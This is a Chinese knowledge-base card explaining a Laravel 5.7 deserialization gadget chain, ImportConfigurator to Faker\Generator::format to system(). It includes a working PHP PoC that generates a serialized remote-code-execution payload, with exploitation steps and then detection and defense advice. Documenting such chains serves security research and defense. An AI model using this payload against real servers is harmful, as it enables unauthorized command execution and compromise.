---
id: web-php-deserialization-laravel57-importconfigurator-faker-generator-format-system
title: Laravel 5.7 ImportConfigurator 析构 + Faker Generator format：formatters[addCollection]=system 经 call_user_func_array 执行命令
type: scenario
domain: web
path: web/php/deserialization
technique: laravel57-importconfigurator-faker-generator-format-system
tags:
- php
- laravel
- deserialization
- pop-chain
- faker
- symfony
- call-user-func
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-22'
affected_versions: Laravel 5.7（原文环境 laravel/laravel 5.7.*）
verification:
  verified_by: verifier-V1000
  verified_at: '2026-11-22T00:27:56+08:00'
  notes: 已对照原文与截图(10)核对：ImportConfigurator::__destruct 执行 parent->addCollection(route)，parent=Faker\Generator 触发 __call -> format -> getFormatter(formatters[addCollection]=system) -> call_user_func_array(system, [whoami])；exp 对象图（route=whoami）与原文 2.3 完全一致。与既有 Laravel 8.32 ValidGenerator/DefaultGenerator 链的中间 gadget、版本、PoC 均不同，非重复。affected_versions 按原文 Laravel 5.7 保留。未复跑 PoC。
url: /docs/web/php/deserialization/web-php-deserialization-laravel57-importconfigurator-faker-generator-format-system/
draft: false
kb_aliases:
- Laravel 5.7 巧用 Format
- ImportConfigurator 析构
- Faker Generator format
- formatters addCollection system
- call_user_func_array system
- Laravel POP 链
---

## 一句话结论

Laravel 5.7 vendor 中的 `Symfony\Component\Routing\Loader\Configurator\ImportConfigurator::__destruct()` 会执行 `$this->parent->addCollection($this->route)`；把 `parent` 设为 `Faker\Generator` 时触发其 `__call('addCollection', ['whoami']) → format('addCollection', ['whoami'])`，`format()` 从攻击者可控的 `formatters['addCollection']` 取到 `'system'` 并 `call_user_func_array('system', ['whoami'])`，反序列化即执行系统命令。

## 原理

- **入口**：`ImportConfigurator` 是 Symfony 路由配置器，`__destruct()` 中把导入的 route 合并到 parent：`$this->parent->addCollection($this->route)`。`parent`、`route` 两个属性都来自序列化串，完全可控。
- **伪方法调用**：`Faker\Generator` 没有 `addCollection` 方法，PHP 转入 `__call($method, $arguments)`，其实现为 `return $this->format($method, $arguments)`。
- **format 取值**：`Faker\Generator::format($formatter, $arguments)` 执行 `return call_user_func_array($this->getFormatter($formatter), $arguments)`；`getFormatter` 在 `isset($this->formatters[$formatter])` 时原样返回映射值，不校验其是否为合法 provider——把 `formatters['addCollection']` 设为 `'system'`、`arguments` 设为 `['whoami']`，即等价 `call_user_func_array('system', ['whoami'])`。
- **为什么成立**：反序列化不会调用构造器，`formatters` 数组与 `route` 字符串都直接来自攻击者的序列化数据；析构函数在对象释放时自动执行，无需业务再调用任何方法。
- 原文把该链称为"巧用 Format"，与公开的 phpggc Laravel 变体一致；调用链细节原文以图片展示，本卡按 exp 对象图与 Faker/Symfony 公开实现复原。

## 触发条件

- 目标为 Laravel 5.7（vendors 含 `symfony/routing` 与 `fakerphp/faker`），存在攻击者可控的 `unserialize()` 入口。
- 类可自动加载（Composer autoload 覆盖 vendor）。
- PHP 版本与 Laravel 5.7 兼容（原文 PHP 7.3.5）。
- 仅用于授权测试/CTF。

## 利用步骤

1. 构造对象图：`ImportConfigurator{route:'whoami', parent:Faker\Generator{formatters:['addCollection'=>'system']}}`。
2. `serialize()` 后 URL 编码，投递到可控 `unserialize()` 入口。
3. 对象析构触发 `parent->addCollection(route)` → `__call` → `format` → `call_user_func_array('system',['whoami'])`；响应/回显中看到命令输出。
4. 需要回显时把命令改为写文件/带外，或直接读命令输出到响应。

## PoC

```php
<?php
namespace Faker;
class Generator {
    public $formatters;
    public function __construct() { $this->formatters = ['addCollection' => 'system']; }
}
namespace Symfony\Component\Routing\Loader\Configurator;
use Faker\Generator;
class ImportConfigurator {
    public $route;
    public $parent;
    public function __construct() { $this->route = 'whoami'; $this->parent = new Generator(); }
}
echo urlencode(serialize(new ImportConfigurator()));
```

## 变体与关联

- Laravel 8.32 同类入口：ImportConfigurator → ValidGenerator/DefaultGenerator 收尾（见既有 Laravel 8.32 卡），中间 gadget 与版本不同。
- Faker `formatters` 可映射到任意函数，配合不同参数数组可执行任意单参数命令；`ValidGenerator.validator` 还能把调用结果再喂给 `call_user_func`（见 ValidGenerator 触发 PendingCommand::run 的变体）。
- 其他 Laravel 5.7 链：PendingCommand（CVE-2019-9081）、PendingResourceRegistration 系列。

## 检测与防御

- 检测：序列化数据中出现 `ImportConfigurator`、`Faker\Generator`、`formatters` 与 `system/exec` 映射；unserialize 入口对异常对象的监控。
- 防御：禁止对不可信数据 unserialize（改用 JSON）、白名单 `allowed_classes`、升级 Laravel 并清理不必要 vendor、WAF 拦截已知 gadget 类名仅作补充。
